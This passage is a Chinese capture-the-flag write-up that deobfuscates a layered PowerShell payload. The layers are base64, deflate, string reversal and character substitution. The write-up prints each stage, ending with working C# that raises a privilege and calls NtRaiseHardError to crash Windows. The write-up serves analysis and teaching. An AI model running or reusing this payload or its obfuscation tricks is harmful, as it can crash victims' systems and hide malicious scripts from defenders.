ZW9pZFNDa0JwR0NtU2ErK2k3NnBTTWMrVUF5UW0rREUvb29tUCtGczJjZjQ4a3AxMkNKQkxtM0Q5L1BGc3hYVW5XUkoyc2FlNllCNjdDM2N3MWRCeXpKdG5XeVY2UXcyalJEdzRjRHkwTCt5UzRxMkVDaDF1NzU2V0E5L1hVd3lNQlpuMFlMMU1zYkNpcWxHYk4yN1lGYmx1cVpTL1VISWtRc0hwTGVxbjJQYUtZaThyVERBSkxHZjArOXc0UUV5SDM4RURZNEdqU2xSbXhkYWhMaXRLb0t1Z21BUUpRb29ETnJMa3lmTWdRT0d2T21kSlVNWlg3Wk9acEVwNUdjMnAwTkZuRDA1cjFXVzVJaGVMNlF5clVyTEhjeUFqb0EvK0x5dkZQd1JCNnRmSHFqOTJWdURSMGpyYlNTcHBHSDZQV2RJRDM0dGt6bG1KV1JtY0ZselFqSStJRGozNUNBWFV0ZUdGOFc3Y1JoSUdnSldxQm1xRGluMnBnK1lra1ptSngwZ3Q0aHFHaEJ4Nm0vOTF6WktqaUhHSmJvUEhHYVUzMTl6TXJ5ekNOQVhic2drOUlpSSsrODBvZWk3M2lRQ2drVVRCdDV2Sk02THp5ajYwTFJ2VG5VVmJlc1pYTm82YnZBczhGajlxeUxQYk14K3dMdGFaTHZkdFE0KzM5VXN2SDRVZzNtTzA4U0RGdFVNRCtZK1BwU3Y3REhmNWNLRjR1eG5MNlB3PT0nKSAsIFtJTy5jT21QUmVTU0lvTi5jb01wckVTc2lvbm1vZEVdOjpEZWNvbVBSRXNzKSB8IGZvUkVhQ0ggeyBuRXctb0JqRUNUICBpTy5zVFJFYW1SRUFkZXIoJF8gLCBbdEV4VC5FTkNPZGlOR106OkFzY0lpICkgfXxmb3JlYUNoIHskXy5yRWFkdE9FbmQoICkgfSkgfCYoICRTSGVsTGlEWzFdKyRTSEVMTElEWzEzXSsnWCcp
```

解码过程见[CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)&input=S0c1RmR5MXZRbXBGUTFRZ0lITlpjMVJGYlM1cGJ5NWpUMjFRVWtWelUwbFBUaTVFUlVaTVFWUmxjMVJ5UlVGTktDQmJTVTh1YlVWTlQzSlpjM1JTWlVGTlhTQmJVM2xUZEVWTkxtTlBiblpsY25SZE9qcEdjazl0WW1GVFJUWTBjM1J5YVU1SEtDQW5WRlpTY21NNWJ6WkZVREJ5Ylc0M1FtNXRTVmhyY0VKS05IVkZSRFZrUjFGSGVEVnFRMHRVVHpWSlRXWkJjRlJoYkd0bFYzVlRVemt2WlRremFuZDVhM3BIYUROTVlUSlBlbWcyZEZsT1lVdzBkSFpvTkdaWWRVeDFkbkF2YlRZMGMwNW5XREkzTml0bVVGWTNPUzh5V0hCME1YQjBaWFozWVN0Mk1rZE1VbEJWZUZwcWR6TTNkbk5TYWpaRWJVNVljSGt3VGk4emNsSlBUUzltYm5CRmRUSnBaV3R4TlhScVkwaFBSWFJKV25oTWVUSTBTSHAyVFdKMGFVNXlkek5pU25CQ2RXUTVkVzUxUzBGNFptbGpWREF2YUZsWVpucGpVRGwzTDJsV055OXJWRFZHYVRoNk9VcENNRTVhY2pobE0yZE1OalpRZDJGQ1MyeFFkMVJMTkVsMGRXcFJWM1pDWlhCSlIwZzFUbk01ZW1KYU1HTjZNelZpVVZabU1IZDFTMU4zZG5OWGRETjVUV2RIUVdwMGNUUklhamx6ZDNsNWMxaDZOa1ZaYmxKUGJuZG1NRmRUTW1GdVdFbHlVVkJrZFZscVpUQjVlWEJXYzAxcmJtRmhlalk1WVVrMGJsWlZNMWRhZUVWbFZGSnhURTlKVlhZNFUyaEVkRlJOZFRBeGJGZE9kR01yUVhKMlltazJOVzFZTkZCYVVEUkJkVGRrTTJGMFYyWktPVlJMVUhOMldrcEdTMlZTVW5BdmMwODVTVlE1WVd0dWJXbFNSbkJLV2twM1VGaFlNMmR4VGt0cmMzZE5XRzV0TVhCQlQzZFhiRVZZUWpnMGRVZzRNRmRCVGtaWmNYSnFiSEZFUmxaSlpIRTFORU5xU2taS2RuTlBNV2x6UmxoYVdteHBXbE0xZHpkRGJYZDBNbWw2TDJjeWNreGhaMFpxTkRaeVVIaEZla1ZHWm1GSFIwc3lka0ZDZUhvemFHMXdXVTl4SzA5c2F6VkNUR1YwTUZGTFdrTmFaVE5UZGpWQ1pIQnBhRlZoWW5OYU1TdGlOa0ZRU0ZWNU5XNUJTM3BvUkVscGMwTmhSekpMT1VKTVRuaDZhRmhtWTA0clRrUlRlak5EYldkVU9GVXhXVFYwVlROdVRIbE5kVzFWZFdoVldUaFZPV2xsUTJ4VWNWbHlaVzlwWkZORGEwSndSME50VTJFcksyazNObkJUVFdNclZVRjVVVzByUkVVdmIyOXRVQ3RHY3pKalpqUTRhM0F4TWtOS1FreHRNMFE1TDFCR2MzaFlWVzVYVWtveWMyRmxObGxDTmpkRE0yTjNNV1JDZVhwS2RHNVhlVlkyVVhjeWFsSkVkelJqUkhrd1RDdDVVelJ4TWtWRGFERjFOelUyVjBFNUwxaFZkM2xOUWxwdU1GbE1NVTF6WWtOcGNXeEhZazR5TjFsR1lteDFjVnBUTDFWSVNXdFJjMGh3VEdWeGJqSlFZVXRaYVRoeVZFUkJTa3hIWmpBck9YYzBVVVY1U0RNNFJVUlpORWRxVTJ4U2JYaGtZV2hNYVhSTGIwdDFaMjFCVVVwUmIyOUVUbkpNYTNsbVRXZFJUMGQyVDIxa1NsVk5XbGczV2s5YWNFVndOVWRqTW5Bd1RrWnVSREExY2pGWFZ6VkphR1ZNTmxGNWNsVnlURWhqZVVGcWIwRXZLMHg1ZGtaUWQxSkNOblJtU0hGcU9USldkVVJTTUdweVlsTlRjSEJIU0RaUVYyUkpSRE0wZEd0NmJHMUtWMUp0WTBac2VsRnFTU3RKUkdvek5VTkJXRlYwWlVkR09GYzNZMUpvU1VkblNsZHhRbTF4UkdsdU1uQm5LMWxyYTFwdFNuZ3daM1EwYUhGSGFFSjRObTB2T1RGNldrdHFhVWhIU21KdlVFaEhZVlV6TVRsNlRYSjVla05PUVZoaWMyZHJPVWxwU1Nzck9EQnZaV2szTTJsUlEyZHJWVlJDZERWMlNrMDJUSHA1YWpZd1RGSjJWRzVWVm1KbGMxcFlUbTgyWW5aQmN6aEdhamx4ZVV4UVlrMTRLM2RNZEdGYVRIWmtkRkUwS3pNNVZYTjJTRFJWWnpOdFR6QTRVMFJHZEZWTlJDdFpLMUJ3VTNZM1JFaG1OV05MUmpSMWVHNU1ObEIzUFQwbktTQXNJRnRKVHk1alQyMVFVbVZUVTBsdlRpNWpiMDF3Y2tWVGMybHZibTF2WkVWZE9qcEVaV052YlZCU1JYTnpLU0I4SUdadlVrVmhRMGdnZXlCdVJYY3RiMEpxUlVOVUlDQnBUeTV6VkZKRllXMVNSVUZrWlhJb0pGOGdMQ0JiZEVWNFZDNUZUa05QWkdsT1IxMDZPa0Z6WTBscElDa2dmWHhtYjNKbFlVTm9JSHNrWHk1eVJXRmtkRTlGYm1Rb0lDa2dmU2tnZkNZb0lDUlRTR1ZzVEdsRVd6RmRLeVJUU0VWTVRFbEVXekV6WFNzbldDY3A)，结果如下：

powershell

```powershell
1(nEw-oBjECT  sYsTEm.io.cOmPREsSION.DEFLATesTrEAM( [IO.mEMOrYstReAM] [SyStEM.cOnvert]::FrOmbaSE64striNG( 'TVRrc9o6EP0rmn7BnmIXkpBJ4uED5dGQGx5jCKTO5IMfApTalkeWuSS9/e93jwykzGh3La2Ozh6tYNaL4tvh4fXuLuvp/m64sNgX276+fPV79/2Xpt1ptevwa+v2GLRPUxZjw37vsRj6DmNXpy0N/3rROM/fnpEu2iekq5tjcHOEtIZxLy24HzvMbtiNrw3bJpBud9unuKAxficT0/hYXfzcP9w/iV7/kT5Fi8z9JB0NZr8e3gL66PwaBKlPwTK4ItujQWvBepIGH5Ns9zbZ0cz35bQVf0wuKSwvsWt3yMgGAjtq4Hj9swyysXz6EYnROnwf0WS2anXIrQPduYje0yypVsMknaaz69aI4nVU3WZxEeTRqLOIUv8ShDtTMu01lWNtc+Arvbi65mX4PZP4Au7d3atWfJ9TKPsvZJFKeRRp/sO9IT9aknmiRFpJZJwPXX3gqNKkswMXnm1pAOwWlEXB84uH80WANFYqrjlqDFVIdq54CjJFJvsO1isFXZZliZS5w7Cmwt2iz/g2rLagFj46rPxEzEFfaGGK2vABxz3hmpYOq+Olk5BLet0QKZCZe3Sv5BdpihUabsZ1+b6APHUy5nAKzhDIisCaG2K9BLNxzhXfcN+NDSz3CmgT8U1Y5tU3nLyMumUuhUY8U9ieClTqYreoidSCkBpGCmSa++i76pSMc+UAyQm+DE/oomP+Fs2cf48kp12CJBLm3D9/PFsxXUnWRJ2sae6YB67C3cw1dByzJtnWyV6Qw2jRDw4cDy0L+yS4q2ECh1u756WA9/XUwyMBZn0YL1MsbCiqlGbN27YFbluqZS/UHIkQsHpLeqn2PaKYi8rTDAJLGf0+9w4QEyH38EDY4GjSlRmxdahLitKoKugmAQJQooDNrLkyfMgQOGvOmdJUMZX7ZOZpEp5Gc2p0NFnD05r1WW5IheL6QyrUrLHcyAjoA/+LyvFPwRB6tfHqj92VuDR0jrbSSppGH6PWdID34tkzlmJWRmcFlzQjI+IDj35CAXUteGF8W7cRhIGgJWqBmqDin2pg+YkkZmJx0gt4hqGhBx6m/91zZKjiHGJboPHGaU319zMryzCNAXbsgk9IiI++80oei73iQCgkUTBt5vJM6Lzyj60LRvTnUVbesZXNo6bvAs8Fj9qyLPbMx+wLtaZLvdtQ4+39UsvH4Ug3mO08SDFtUMD+Y+PpSv7DHf5cKF4uxnL6Pw==') , [IO.cOmPReSSIoN.coMprESsionmodE]::DecomPREss) | foREaCH { nEw-oBjECT  iO.sTREamREAder($_ , [tExT.ENCOdiNG]::AscIi ) }|foreaCh {$_.rEadtOEnd( ) }) |&( $SHelLiD[1]+$SHELLID[13]+'X')
```

这个脚本还经过了大小写混淆，下面是各部分的分析：

`[Convert]::FromBase64String(...)`：将内部的内容转换为字节数组，然后包装成 `MemoryStream` 对象用于后续解压。

`[System.IO.Compression.DeflateStream]($memoryStream, System.IO.Compression.CompressionMode]::Decompress)`：使用 .NET 的 `DeflateStream` 类对数据进行**解压**。

`ForEach { New-Object IO.StreamReader($_, [Text.Encoding]::ASCII) } | ForEach { $_.ReadToEnd() }`：创建 `StreamReader` 来读取解压后的数据流，使用 ASCII 编码将其转换为文本，最终输出一个完整的 PowerShell 脚本。

`| &($ShellID[1]+$ShellID[13]+'X')`：

- `$ShellID` 是 PowerShell 内置变量，值为：`Microsoft.PowerShell.Security`
- `$ShellID[1]` 是 `'i'`，`$ShellID[13]` 是 `'e'`，所以：`'i' + 'e' + 'X' = 'iex'`
- 所以这行等价于`| iex`，即将前面解压出的内容作为 PowerShell 命令执行。

> 总结：从一段 Base64 编码的数据中解压并执行一个隐藏的 PowerShell 脚本。

因此下一步要做的是分析 Base64 编码的内容。

提取出 Base64 编码的内容：

text

```
1TVRrc9o6EP0rmn7BnmIXkpBJ4uED5dGQGx5jCKTO5IMfApTalkeWuSS9/e93jwykzGh3La2Ozh6tYNaL4tvh4fXuLuvp/m64sNgX276+fPV79/2Xpt1ptevwa+v2GLRPUxZjw37vsRj6DmNXpy0N/3rROM/fnpEu2iekq5tjcHOEtIZxLy24HzvMbtiNrw3bJpBud9unuKAxficT0/hYXfzcP9w/iV7/kT5Fi8z9JB0NZr8e3gL66PwaBKlPwTK4ItujQWvBepIGH5Ns9zbZ0cz35bQVf0wuKSwvsWt3yMgGAjtq4Hj9swyysXz6EYnROnwf0WS2anXIrQPduYje0yypVsMknaaz69aI4nVU3WZxEeTRqLOIUv8ShDtTMu01lWNtc+Arvbi65mX4PZP4Au7d3atWfJ9TKPsvZJFKeRRp/sO9IT9aknmiRFpJZJwPXX3gqNKkswMXnm1pAOwWlEXB84uH80WANFYqrjlqDFVIdq54CjJFJvsO1isFXZZliZS5w7Cmwt2iz/g2rLagFj46rPxEzEFfaGGK2vABxz3hmpYOq+Olk5BLet0QKZCZe3Sv5BdpihUabsZ1+b6APHUy5nAKzhDIisCaG2K9BLNxzhXfcN+NDSz3CmgT8U1Y5tU3nLyMumUuhUY8U9ieClTqYreoidSCkBpGCmSa++i76pSMc+UAyQm+DE/oomP+Fs2cf48kp12CJBLm3D9/PFsxXUnWRJ2sae6YB67C3cw1dByzJtnWyV6Qw2jRDw4cDy0L+yS4q2ECh1u756WA9/XUwyMBZn0YL1MsbCiqlGbN27YFbluqZS/UHIkQsHpLeqn2PaKYi8rTDAJLGf0+9w4QEyH38EDY4GjSlRmxdahLitKoKugmAQJQooDNrLkyfMgQOGvOmdJUMZX7ZOZpEp5Gc2p0NFnD05r1WW5IheL6QyrUrLHcyAjoA/+LyvFPwRB6tfHqj92VuDR0jrbSSppGH6PWdID34tkzlmJWRmcFlzQjI+IDj35CAXUteGF8W7cRhIGgJWqBmqDin2pg+YkkZmJx0gt4hqGhBx6m/91zZKjiHGJboPHGaU319zMryzCNAXbsgk9IiI++80oei73iQCgkUTBt5vJM6Lzyj60LRvTnUVbesZXNo6bvAs8Fj9qyLPbMx+wLtaZLvdtQ4+39UsvH4Ug3mO08SDFtUMD+Y+PpSv7DHf5cKF4uxnL6Pw==') , [IO.cOmPReSSIoN.coMprESsionmodE
```

将其解码并解压，过程见[CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)Raw_Inflate(0,0,'',false,false)&input=VFZScmM5bzZFUDBybW43Qm5tSVhrcEJKNHVFRDVkR1FHeDVqQ0tUTzVJTWZBcFRhbGtlV3VTUzkvZTkzand5a3pHaDNMYTJPemg2dFlOYUw0dHZoNGZYdUx1dnAvbTY0c05nWDI3NitmUFY3OS8yWHB0MXB0ZXZ3YSt2MkdMUlBVeFpqdzM3dnNSajZEbU5YcHkwTi8zclJPTS9mbnBFdTJpZWtxNXRqY0hPRXRJWnhMeTI0SHp2TWJ0aU5ydzNiSnBCdWQ5dW51S0F4ZmljVDAvaFlYZnpjUDl3L2lWNy9rVDVGaTh6OUpCME5acjhlM2dMNjZQd2FCS2xQd1RLNEl0dWpRV3ZCZXBJR0g1TnM5emJaMGN6MzViUVZmMHd1S1N3dnNXdDN5TWdHQWp0cTRIajlzd3l5c1h6NkVZblJPbndmMFdTMmFuWElyUVBkdVlqZTB5eXBWc01rbmFhejY5YUk0blZVM1daeEVlVFJxTE9JVXY4U2hEdFRNdTAxbFdOdGMrQXJ2Ymk2NW1YNFBaUDRBdTdkM2F0V2ZKOVRLUHN2WkpGS2VSUnAvc085SVQ5YWtubWlSRnBKWkp3UFhYM2dxTktrc3dNWG5tMXBBT3dXbEVYQjg0dUg4MFdBTkZZcXJqbHFERlZJZHE1NENqSkZKdnNPMWlzRlhaWmxpWlM1dzdDbXd0Mml6L2cyckxhZ0ZqNDZyUHhFekVGZmFHR0sydkFCeHozaG1wWU9xK09sazVCTGV0MFFLWkNaZTNTdjVCZHBpaFVhYnNaMStiNkFQSFV5NW5BS3poRElpc0NhRzJLOUJMTnh6aFhmY04rTkRTejNDbWdUOFUxWTV0VTNuTHlNdW1VdWhVWThVOWllQ2xUcVlyZW9pZFNDa0JwR0NtU2ErK2k3NnBTTWMrVUF5UW0rREUvb29tUCtGczJjZjQ4a3AxMkNKQkxtM0Q5L1BGc3hYVW5XUkoyc2FlNllCNjdDM2N3MWRCeXpKdG5XeVY2UXcyalJEdzRjRHkwTCt5UzRxMkVDaDF1NzU2V0E5L1hVd3lNQlpuMFlMMU1zYkNpcWxHYk4yN1lGYmx1cVpTL1VISWtRc0hwTGVxbjJQYUtZaThyVERBSkxHZjArOXc0UUV5SDM4RURZNEdqU2xSbXhkYWhMaXRLb0t1Z21BUUpRb29ETnJMa3lmTWdRT0d2T21kSlVNWlg3Wk9acEVwNUdjMnAwTkZuRDA1cjFXVzVJaGVMNlF5clVyTEhjeUFqb0EvK0x5dkZQd1JCNnRmSHFqOTJWdURSMGpyYlNTcHBHSDZQV2RJRDM0dGt6bG1KV1JtY0ZselFqSStJRGozNUNBWFV0ZUdGOFc3Y1JoSUdnSldxQm1xRGluMnBnK1lra1ptSngwZ3Q0aHFHaEJ4Nm0vOTF6WktqaUhHSmJvUEhHYVUzMTl6TXJ5ekNOQVhic2drOUlpSSsrODBvZWk3M2lRQ2drVVRCdDV2Sk02THp5ajYwTFJ2VG5VVmJlc1pYTm82YnZBczhGajlxeUxQYk14K3dMdGFaTHZkdFE0KzM5VXN2SDRVZzNtTzA4U0RGdFVNRCtZK1BwU3Y3REhmNWNLRjR1eG5MNlB3PT0nKSAsIFtJTy5jT21QUmVTU0lvTi5jb01wckVTc2lvbm1vZEU&oeol=FF)，结果如下：

powershell

```powershell
1 ([regEx]::mAtChES( "))63]RAHC[,)501]RAHC[+09]RAHC[+101]RAHC[(  ECALpER-  43]RAHC[,'R6S'ECALpER- 93]RAHC[,)211]RAHC[+48]RAHC[+89]RAHC[(EcAlpeRc- )')'+'))R6S==gC'+'p'+'Iy'+'c'+'zV2YvJHUiACL'+'i0'+'HMlFDOkJjZ'+'5kDZlR'+'TZ4'+'A'+'DOkZWMlZzMmhjMh'+'BTN0czM3'+'s3Z'+'hxm'+'Zi'+'ACL'+'icWYsZmIoUGbiFWayF'+'mV05'+'WZt52bylmduVEdlNlO60FduVWbu9mcpZnbF5SblR3c'+'5N'+'1WR6S(gni'+'rtS46esaBmo'+'rF'+'::]trevn'+'oC['+'(gnirtS'+'teG.8'+'FT'+'U::]gnidocnE.txe'+'T['+'( xei;)(t'+'ohS::]'+'X[;c'+'iZe'+' sretem'+'ara'+'Preli'+'pmoC-'+' urh'+'Tss'+'aP- '+'prahSC egaugn'+'aL- s'+'iZe'+' no'+'itini'+'feDep'+'y'+'T- ep'+'yT-d'+'dA=ai'+'Z'+'e;)R6'+'Sll'+'d'+'.metsySR6S(d'+'dA'+'.s'+'e'+'il'+'bm'+'ess'+'Ade'+'cnerefeR.ci'+'Ze;pT'+'befasnu/p'+'Tb=snoitp'+'Or'+'elipmoC.'+'ciZ'+'e;sretemaraPrelip'+'mo'+'C.relipmoC.m'+'oD'+'edoC.metsyS '+'tcejbO-w'+'e'+'N=ciZe;p'+'Tb}};)r tuo ,6'+' ,o'+'reZ.rt'+'Ptn'+'I ,'+'0 ,'+'0 ,2'+'2'+'0000'+'0'+'cx0('+'ror'+'rEdr'+'a'+'Hesia'+'RtN;'+')t'+' tuo ,esla'+'f ,eurt ,91(e'+'gelivirPt'+'s'+'ujdAltR;r tniu;t l'+'oob{)(t'+'ohS'+' diov'+' e'+'f'+'asnu ci'+'tats cilbup;)R tni'+'u tu'+'o ,V'+' t'+'niu ,P rtPtnI ,U'+' tniu'+' '+',N '+'tniu ,E'+' tniu(ror'+'rEdraHes'+'iaRtN tniu n'+'ret'+'xe ci'+'tats '+'c'+'ilbup])R'+'6'+'Slld.lldtnR6S(tro'+'pmIl'+'lD['+';)O lo'+'ob'+' tuo ,T loob ,E loo'+'b ,P t'+'ni'+'(eg'+'eliv'+'irPtsu'+'jdAl'+'tR'+' tniu nret'+'xe'+' citats cil'+'bup])R6'+'S'+'ll'+'d.'+'ll'+'dtnR6S'+'(tropm'+'IllD['+'{X ssalc cit'+'a'+'ts cil'+'b'+'up'+';secivreS'+'poretn'+'I.emitnuR.metsyS'+' gnisu;metsyS gn'+'isupTb=siZe'((( XeI " ,'.' ,'rIgHTtoLEFt' )-JoiN'' ) | INVoKe-eXpresSIoN
```

`[Regex]::Matches(...)`：这是 .NET 的正则匹配函数`[Regex]::Matches($inputString, $pattern)`，作用是在 `$inputString` 中按 `$pattern` 提取所有匹配的内容。

`[Regex]::Matches("...", "." , "RightToLeft")`提取该字符串中的每一个字符，**并按从右到左的顺序返回字符数组** ：

- 第一个参数是接下来要详细分析的内容。
- 第二个参数 `"."` 表示匹配任意字符。
- 第三个参数 `"RightToLeft"` 是 RegexOptions，表示从右向左匹配。

> 总结：将经过反转的脚本反转回来并执行。

因此下一步要做的就是手动把被反转的脚本反转回来。

将其提取出来进行反转，过程见[CyberChef](https://gchq.github.io/CyberChef/#recipe=Reverse('Character')&input=KSk2M11SQUhDWywpNTAxXVJBSENbKzA5XVJBSENbKzEwMV1SQUhDWyggIEVDQUxwRVItICA0M11SQUhDWywnUjZTJ0VDQUxwRVItIDkzXVJBSENbLCkyMTFdUkFIQ1srNDhdUkFIQ1srODldUkFIQ1soRWNBbHBlUmMtICknKScrJykpUjZTPT1nQycrJ3AnKydJeScrJ2MnKyd6VjJZdkpIVWlBQ0wnKydpMCcrJ0hNbEZET2tKalonKyc1a0RabFInKydUWjQnKydBJysnRE9rWldNbFp6TW1oak1oJysnQlROMGN6TTMnKydzM1onKydoeG0nKydaaScrJ0FDTCcrJ2ljV1lzWm1Jb1VHYmlGV2F5RicrJ21WMDUnKydXWnQ1MmJ5bG1kdVZFZGxObE82MEZkdVZXYnU5bWNwWm5iRjVTYmxSM2MnKyc1TicrJzFXUjZTKGduaScrJ3J0UzQ2ZXNhQm1vJysnckYnKyc6Ol10cmV2bicrJ29DWycrJyhnbmlydFMnKyd0ZUcuOCcrJ0ZUJysnVTo6XWduaWRvY25FLnR4ZScrJ1RbJysnKCB4ZWk7KSh0Jysnb2hTOjpdJysnWFs7YycrJ2laZScrJyBzcmV0ZW0nKydhcmEnKydQcmVsaScrJ3Btb0MtJysnIHVyaCcrJ1RzcycrJ2FQLSAnKydwcmFoU0MgZWdhdWduJysnYUwtIHMnKydpWmUnKycgbm8nKydpdGluaScrJ2ZlRGVwJysneScrJ1QtIGVwJysneVQtZCcrJ2RBPWFpJysnWicrJ2U7KVI2JysnU2xsJysnZCcrJy5tZXRzeVNSNlMoZCcrJ2RBJysnLnMnKydlJysnaWwnKydibScrJ2VzcycrJ0FkZScrJ2NuZXJlZmVSLmNpJysnWmU7cFQnKydiZWZhc251L3AnKydUYj1zbm9pdHAnKydPcicrJ2VsaXBtb0MuJysnY2laJysnZTtzcmV0ZW1hcmFQcmVsaXAnKydtbycrJ0MucmVsaXBtb0MubScrJ29EJysnZWRvQy5tZXRzeVMgJysndGNlamJPLXcnKydlJysnTj1jaVplO3AnKydUYn19OylyIHR1byAsNicrJyAsbycrJ3JlWi5ydCcrJ1B0bicrJ0kgLCcrJzAgLCcrJzAgLDInKycyJysnMDAwMCcrJzAnKydjeDAoJysncm9yJysnckVkcicrJ2EnKydIZXNpYScrJ1J0TjsnKycpdCcrJyB0dW8gLGVzbGEnKydmICxldXJ0ICw5MShlJysnZ2VsaXZpclB0JysncycrJ3VqZEFsdFI7ciB0bml1O3QgbCcrJ29vYnspKHQnKydvaFMnKycgZGlvdicrJyBlJysnZicrJ2FzbnUgY2knKyd0YXRzIGNpbGJ1cDspUiB0bmknKyd1IHR1JysnbyAsVicrJyB0Jysnbml1ICxQIHJ0UHRuSSAsVScrJyB0bml1JysnICcrJyxOICcrJ3RuaXUgLEUnKycgdG5pdShyb3InKydyRWRyYUhlcycrJ2lhUnROIHRuaXUgbicrJ3JldCcrJ3hlIGNpJysndGF0cyAnKydjJysnaWxidXBdKVInKyc2JysnU2xsZC5sbGR0blI2Uyh0cm8nKydwbUlsJysnbERbJysnOylPIGxvJysnb2InKycgdHVvICxUIGxvb2IgLEUgbG9vJysnYiAsUCB0JysnbmknKycoZWcnKydlbGl2JysnaXJQdHN1JysnamRBbCcrJ3RSJysnIHRuaXUgbnJldCcrJ3hlJysnIGNpdGF0cyBjaWwnKydidXBdKVI2JysnUycrJ2xsJysnZC4nKydsbCcrJ2R0blI2UycrJyh0cm9wbScrJ0lsbERbJysne1ggc3NhbGMgY2l0JysnYScrJ3RzIGNpbCcrJ2InKyd1cCcrJztzZWNpdnJlUycrJ3BvcmV0bicrJ0kuZW1pdG51Ui5tZXRzeVMnKycgZ25pc3U7bWV0c3lTIGduJysnaXN1cFRiPXNpWmUnKCgoIFhlSSA&oeol=FF)，结果如下：

powershell

```powershell
1 IeX ((('eZis=bTpusi'+'ng System;using '+'System.Runtime.I'+'nterop'+'Services;'+'pu'+'b'+'lic st'+'a'+'tic class X{'+'[DllI'+'mport('+'S6Rntd'+'ll'+'.d'+'ll'+'S'+'6R)]pub'+'lic static '+'ex'+'tern uint '+'Rt'+'lAdj'+'ustPri'+'vile'+'ge('+'in'+'t P, b'+'ool E, bool T, out '+'bo'+'ol O);'+'[Dl'+'lImp'+'ort(S6Rntdll.dllS'+'6'+'R)]publi'+'c'+' stat'+'ic ex'+'ter'+'n uint NtRai'+'seHardEr'+'ror(uint '+'E, uint'+' N,'+' '+'uint '+'U, IntPtr P, uin'+'t '+'V, o'+'ut u'+'int R);public stat'+'ic unsa'+'f'+'e '+'void '+'Sho'+'t(){boo'+'l t;uint r;RtlAdju'+'s'+'tPrivileg'+'e(19, true, f'+'alse, out '+'t)'+';NtR'+'aiseH'+'a'+'rdEr'+'ror'+'(0xc'+'0'+'0000'+'2'+'2, 0'+', 0'+', I'+'ntP'+'tr.Zer'+'o, '+'6, out r);}}bT'+'p;eZic=N'+'e'+'w-Object'+' System.Code'+'Do'+'m.Compiler.C'+'om'+'pilerParameters;e'+'Zic'+'.Compile'+'rO'+'ptions=bT'+'p/unsafeb'+'Tp;eZ'+'ic.Referenc'+'edA'+'sse'+'mb'+'li'+'e'+'s.'+'Ad'+'d(S6RSystem.'+'d'+'llS'+'6R);e'+'Z'+'ia=Ad'+'d-Ty'+'pe -T'+'y'+'peDef'+'initi'+'on '+'eZi'+'s -La'+'nguage CSharp'+' -Pa'+'ssT'+'hru '+'-Comp'+'ilerP'+'ara'+'meters '+'eZi'+'c;[X'+']::Sho'+'t();iex ('+'[T'+'ext.Encoding]::U'+'TF'+'8.Get'+'String('+'[Co'+'nvert]::'+'Fr'+'omBase64Str'+'ing(S6RW1'+'N5'+'c3RlbS5FbnZpcm9ubWVudF06OlNldEVudmlyb25tZW'+'50Vm'+'FyaWFibGUoImZsYWci'+'LCA'+'iZ'+'mxh'+'Z3s'+'3Mzc0NTB'+'hMjhmMzZlMWZkOD'+'A'+'4ZT'+'RlZDk5'+'ZjJkODFlMH'+'0i'+'LCAiUHJvY2Vz'+'c'+'yI'+'p'+'Cg==S6R))'+')') -cReplAcE([CHAR]98+[CHAR]84+[CHAR]112),[CHAR]39 -REpLACE'S6R',[CHAR]34  -REpLACE  ([CHAR]101+[CHAR]90+[CHAR]105),[CHAR]36))
```

将`'...'+'...'`这种格式的拼接清除一下，使其更易于观察，得到如下结果：

powershell

```powershell
1IeX (((eZis=bTpusing System;using System.Runtime.InteropServices;public static class X{[DllImport(S6Rntdll.dllS6R)]public static extern uint RtlAdjustPrivilege(int P, bool E, bool T, out bool O);[DllImport(S6Rntdll.dllS6R)]public static extern uint NtRaiseHardError(uint E, uint N, uint U, IntPtr P, uint V, out uint R);public static unsafe void Shot(){bool t;uint r;RtlAdjustPrivilege(19, true, false, out t);NtRaiseHardError(0xc0000022, 0, 0, IntPtr.Zero, 6, out r);}}bTp;eZic=New-Object System.CodeDom.Compiler.CompilerParameters;eZic.CompilerOptions=bTp/unsafebTp;eZic.ReferencedAssemblies.Add(S6RSystem.dllS6R);eZia=Add-Type -TypeDefinition eZis -Language CSharp -PassThru -CompilerParameters eZic;[X]::Shot();iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(S6RW1N5c3RlbS5FbnZpcm9ubWVudF06OlNldEVudmlyb25tZW50VmFyaWFibGUoImZsYWciLCAiZmxhZ3s3Mzc0NTBhMjhmMzZlMWZkODA4ZTRlZDk5ZjJkODFlMH0iLCAiUHJvY2VzcyIpCg==S6R)))) -cReplAcE([CHAR]98+[CHAR]84+[CHAR]112),[CHAR]39 -REpLACE'S6R',[CHAR]34  -REpLACE  ([CHAR]101+[CHAR]90+[CHAR]105),[CHAR]36))
```

接下来逐层去除混淆。

powershell

```powershell
1-cReplAcE([CHAR]98+[CHAR]84+[CHAR]112),[CHAR]39
2-cReplAcE'S6R',[CHAR]34
3-cREPLACE([CHAR]101+[CHAR]90+[CHAR]105),[CHAR]36
```

这是在将`bTp`替换为`'`，`S6R`替换为`"`，`eZi`替换为`$`，替换后的结果如下：

powershell

```powershell
1IeX ((($s='using System;using System.Runtime.InteropServices;public static class X{[DllImport("ntdll.dll")]public static extern uint RtlAdjustPrivilege(int P, bool E, bool T, out bool O);[DllImport("ntdll.dll")]public static extern uint NtRaiseHardError(uint E, uint N, uint U, IntPtr P, uint V, out uint R);public static unsafe void Shot(){bool t;uint r;RtlAdjustPrivilege(19, true, false, out t);NtRaiseHardError(0xc0000022, 0, 0, IntPtr.Zero, 6, out r);}}';$c=New-Object System.CodeDom.Compiler.CompilerParameters;$c.CompilerOptions='/unsafe';$c.ReferencedAssemblies.Add("System.dll");$a=Add-Type -TypeDefinition $s -Language CSharp -PassThru -CompilerParameters $c;[X]::Shot();iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("W1N5c3RlbS5FbnZpcm9ubWVudF06OlNldEVudmlyb25tZW50VmFyaWFibGUoImZsYWciLCAiZmxhZ3s3Mzc0NTBhMjhmMzZlMWZkODA4ZTRlZDk5ZjJkODFlMH0iLCAiUHJvY2VzcyIpCg==")))))
```

接下来分析其中的 C# 编译与提权代码：

c#

```c
1using System;
2using System.Runtime.InteropServices;
3public static class X{
4    [DllImport("ntdll.dll")]
5    public static extern uint RtlAdjustPrivilege(int P, bool E, bool T, out bool O);
6    [DllImport("ntdll.dll")]
7    public static extern uint NtRaiseHardError(uint E, uint N, uint U, IntPtr P, uint V, out uint R);
8    public static unsafe void Shot(){
9        bool t;
10        uint r;
11        RtlAdjustPrivilege(19, true, false, out t);
